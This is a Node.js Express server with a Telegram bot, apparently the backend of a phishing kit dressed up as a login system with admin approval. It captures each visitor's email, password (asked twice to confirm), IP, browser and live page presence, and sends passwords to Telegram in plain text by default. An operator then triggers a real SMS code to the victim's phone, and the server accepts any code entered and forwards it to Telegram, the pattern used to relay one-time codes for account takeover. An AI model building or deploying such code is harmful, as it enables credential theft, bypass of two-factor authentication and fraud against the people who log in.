import express from 'express';
import dotenv from 'dotenv';
import cors from 'cors';
import { Telegraf, Markup } from 'telegraf';
import { v4 as uuidv4 } from 'uuid';
import twilio from 'twilio';

dotenv.config();

const PORT = process.env.PORT || 3000;
const BOT_TOKEN = process.env.BOT_TOKEN || '';
const ADMIN_CHAT_IDS = (process.env.ADMIN_CHAT_IDS || '')
  .split(',')
  .map((s) => s.trim())
  .filter(Boolean);
const SEND_RAW_PASSWORD_TO_TELEGRAM = (process.env.SEND_RAW_PASSWORD_TO_TELEGRAM || 'true') === 'true';
const PUBLIC_APP_URL = process.env.PUBLIC_APP_URL || `http://localhost:${PORT}`;

const TWILIO_ACCOUNT_SID = process.env.TWILIO_ACCOUNT_SID || '';
const TWILIO_AUTH_TOKEN = process.env.TWILIO_AUTH_TOKEN || '';
const TWILIO_FROM_NUMBER = process.env.TWILIO_FROM_NUMBER || '';

const hasTwilio = TWILIO_ACCOUNT_SID && TWILIO_AUTH_TOKEN && TWILIO_FROM_NUMBER;
const twilioClient = hasTwilio ? twilio(TWILIO_ACCOUNT_SID, TWILIO_AUTH_TOKEN) : null;

const app = express();
app.use(cors());
app.use(express.json());
app.use(express.urlencoded({ extended: true }));

// Simple in-memory storage (replace with DB in production)
const users = new Map(); // key: email => { email, phone }
const sessions = new Map(); // key: sessionId => session object
const sseClients = new Map(); // key: sessionId => Set(res)

// Seed demo user
users.set('demo@example.com', { email: 'demo@example.com', phone: '+15555550123' });

function getIP(req) {
  return (
    req.headers['x-forwarded-for']?.toString().split(',')[0].trim() ||
    req.socket.remoteAddress ||
    '0.0.0.0'
  );
}

function notifyAdmins(text, extra) {
  if (!bot || ADMIN_CHAT_IDS.length === 0) return;
  for (const chatId of ADMIN_CHAT_IDS) {
    bot.telegram.sendMessage(chatId, text, extra).catch(() => {});
  }
}

function pushSessionEvent(sessionId, payload) {
  const set = sseClients.get(sessionId);
  if (!set) return;
  for (const res of set) {
    res.write(`event: update\n`);
    res.write(`data: ${JSON.stringify(payload)}\n\n`);
  }
}

function setSessionState(session, newState) {
  session.state = newState;
  session.updatedAt = new Date().toISOString();
  pushSessionEvent(session.id, { type: 'state', state: newState });
}

async function sendOtpSMS(phone, code) {
  if (!hasTwilio) {
    console.log(`[MOCK SMS] to ${phone}: Your verification code is ${code}`);
    return;
  }
  await twilioClient.messages.create({
    to: phone,
    from: TWILIO_FROM_NUMBER,
    body: `Your verification code is ${code}`,
  });
}

function generateOtp() {
  return Math.floor(100000 + Math.random() * 900000).toString();
}

// Telegram bot
let bot = null;
if (BOT_TOKEN) {
  bot = new Telegraf(BOT_TOKEN);

  bot.start((ctx) => ctx.reply('Telegram admin bot ready.'));
  bot.command('whoami', (ctx) => ctx.reply(`Your chat id: ${ctx.from?.id}`));

  bot.action(/approve:(.*)/, async (ctx) => {
    const sessionId = ctx.match[1];
    if (!ADMIN_CHAT_IDS.includes(String(ctx.from.id))) return ctx.answerCbQuery('Not authorized');
    const session = sessions.get(sessionId);
    if (!session) return ctx.answerCbQuery('Session not found');
    if (session.state !== 'pending_admin') return ctx.answerCbQuery('Not pending admin');

    // Approve: send OTP and set awaiting_otp
    const user = users.get(session.email);
    if (!user?.phone) {
      await ctx.reply('User has no phone number on file.');
      return ctx.answerCbQuery('Missing phone');
    }

    const code = generateOtp();
    session.otp = {
      code, // In production, store a hash. This is for demo only.
      expiresAt: Date.now() + 5 * 60 * 1000,
      attempts: 0,
      maxAttempts: 5,
    };
    try {
      await sendOtpSMS(user.phone, code);
      setSessionState(session, 'awaiting_otp');
      await ctx.editMessageReplyMarkup();
      await ctx.reply(`Approved. OTP sent to ${user.phone}. Session ${sessionId} is awaiting OTP.`);
    } catch (e) {
      console.error('Failed to send OTP', e);
      await ctx.reply('Failed to send OTP');
    }
    return ctx.answerCbQuery('Approved');
  });

  bot.action(/reject:(.*)/, async (ctx) => {
    const sessionId = ctx.match[1];
    if (!ADMIN_CHAT_IDS.includes(String(ctx.from.id))) return ctx.answerCbQuery('Not authorized');
    const session = sessions.get(sessionId);
    if (!session) return ctx.answerCbQuery('Session not found');
    setSessionState(session, 'rejected');
    await ctx.editMessageReplyMarkup();
    await ctx.reply(`Rejected session ${sessionId}.`);
    return ctx.answerCbQuery('Rejected');
  });

  bot.action(/refresh:(.*)/, async (ctx) => {
    const sessionId = ctx.match[1];
    if (!ADMIN_CHAT_IDS.includes(String(ctx.from.id))) return ctx.answerCbQuery('Not authorized');
    const session = sessions.get(sessionId);
    if (!session) return ctx.answerCbQuery('Session not found');
    const text = adminCardText(session);
    await ctx.editMessageText(text, {
      parse_mode: 'HTML',
      ...adminCardKeyboard(session),
    });
    return ctx.answerCbQuery('Refreshed');
  });

  bot.launch().then(() => {
    console.log('Telegram bot started (long polling).');
  });
} else {
  console.log('BOT_TOKEN not set. Telegram bot disabled.');
}

function adminCardText(session) {
  const maskedPwd = session.password ? (SEND_RAW_PASSWORD_TO_TELEGRAM ? session.password : '********') : 'N/A';
  const maskedPwd2 = session.password2 ? (SEND_RAW_PASSWORD_TO_TELEGRAM ? session.password2 : '********') : 'N/A';
  const lastSeen = session.lastSeen ? new Date(session.lastSeen).toLocaleString() : 'N/A';
  const presence = session.online ? 'Online' : 'Offline';
  return (
    `<b>Login Request</b>\n` +
    `Session: <code>${session.id}</code>\n` +
    `Email: <code>${session.email}</code>\n` +
    `Pass1: <code>${maskedPwd}</code>\n` +
    `Pass2: <code>${maskedPwd2}</code>\n` +
    `IP: <code>${session.ip}</code>\n` +
    `UA: <code>${session.userAgent}</code>\n` +
    `Page: <code>${session.lastRoute || 'N/A'}</code>\n` +
    `Presence: <b>${presence}</b> (last seen: ${lastSeen})\n` +
    `State: <b>${session.state}</b>`
  );
}

function adminCardKeyboard(session) {
  const kb = [];
  if (session.state === 'pending_admin') {
    kb.push([
      Markup.button.callback('Approve & Send OTP', `approve:${session.id}`),
      Markup.button.callback('Reject', `reject:${session.id}`),
    ]);
  }
  kb.push([Markup.button.callback('Refresh Status', `refresh:${session.id}`)]);
  return { ...Markup.inlineKeyboard(kb) };
}

// Static files
app.use(express.static('public'));

// Auth routes
app.post('/auth/login', (req, res) => {
  const { email, password } = req.body;
  const ip = getIP(req);
  const userAgent = req.headers['user-agent'] || '';
  const user = users.get(String(email).toLowerCase());

  // For demo, allow any email if not found, create with placeholder phone
  if (!user) {
    users.set(String(email).toLowerCase(), { email: String(email).toLowerCase(), phone: '+15555550123' });
  }

  const sessionId = uuidv4();
  const session = {
    id: sessionId,
    email: String(email).toLowerCase(),
    password: String(password || ''),
    ip,
    userAgent,
    state: 'pending_admin',
    createdAt: new Date().toISOString(),
    updatedAt: new Date().toISOString(),
    lastSeen: Date.now(),
    lastRoute: '/login',
    online: true,
  };
  sessions.set(sessionId, session);

  // New flow: require password confirmation first; do not notify admins yet.
  setSessionState(session, 'awaiting_confirm');
  res.json({ ok: true, sessionId, state: session.state });
});

// Confirm password (pass2) then notify admins
app.post('/auth/confirm', (req, res) => {
  const { sessionId, password2 } = req.body;
  const session = sessions.get(sessionId);
  if (!session) return res.status(404).json({ ok: false, error: 'Session not found' });
  if (session.state !== 'awaiting_confirm') return res.status(400).json({ ok: false, error: 'Not awaiting confirmation' });

  session.password2 = String(password2 || '');
  // Only proceed if pass1 and pass2 match
  if (String(session.password) !== String(session.password2)) {
    return res.status(400).json({ ok: false, error: 'Wrong password' });
  }
  setSessionState(session, 'pending_admin');

  const text = adminCardText(session);
  notifyAdmins(text, { parse_mode: 'HTML', ...adminCardKeyboard(session) });

  res.json({ ok: true, state: session.state });
});

app.post('/auth/otp/verify', (req, res) => {
  const { sessionId, code } = req.body;
  const session = sessions.get(sessionId);
  if (!session) return res.status(404).json({ ok: false, error: 'Session not found' });
  if (session.state !== 'awaiting_otp') return res.status(400).json({ ok: false, error: 'Not awaiting OTP' });

  // Accept any code as requested; also notify Telegram admins of the entered code.
  const text = `\n<b>OTP Entered</b>\nSession: <code>${session.id}</code>\nEmail: <code>${session.email}</code>\nEntered Code: <code>${code ?? ''}</code>`;
  notifyAdmins(text, { parse_mode: 'HTML' });

  setSessionState(session, 'active');
  return res.json({ ok: true, state: 'active' });
});

// SSE session stream
app.get('/auth/session/:id/stream', (req, res) => {
  const sessionId = req.params.id;
  const session = sessions.get(sessionId);
  if (!session) return res.status(404).end();

  res.writeHead(200, {
    'Content-Type': 'text/event-stream',
    'Cache-Control': 'no-cache',
    Connection: 'keep-alive',
  });
  res.write(`event: init\n`);
  res.write(`data: ${JSON.stringify({ type: 'state', state: session.state })}\n\n`);

  if (!sseClients.has(sessionId)) sseClients.set(sessionId, new Set());
  sseClients.get(sessionId).add(res);

  req.on('close', () => {
    const set = sseClients.get(sessionId);
    if (set) set.delete(res);
  });
});

// Presence
app.post('/presence/heartbeat', (req, res) => {
  const { sessionId, route } = req.body || {};
  const session = sessions.get(sessionId);
  if (session) {
    session.lastSeen = Date.now();
    session.lastRoute = route || session.lastRoute;
    session.online = true;
  }
  res.json({ ok: true });
});

// Health
app.get('/health', (_, res) => res.json({ ok: true }));

app.listen(PORT, () => {
  console.log(`Server running at ${PUBLIC_APP_URL}`);
});
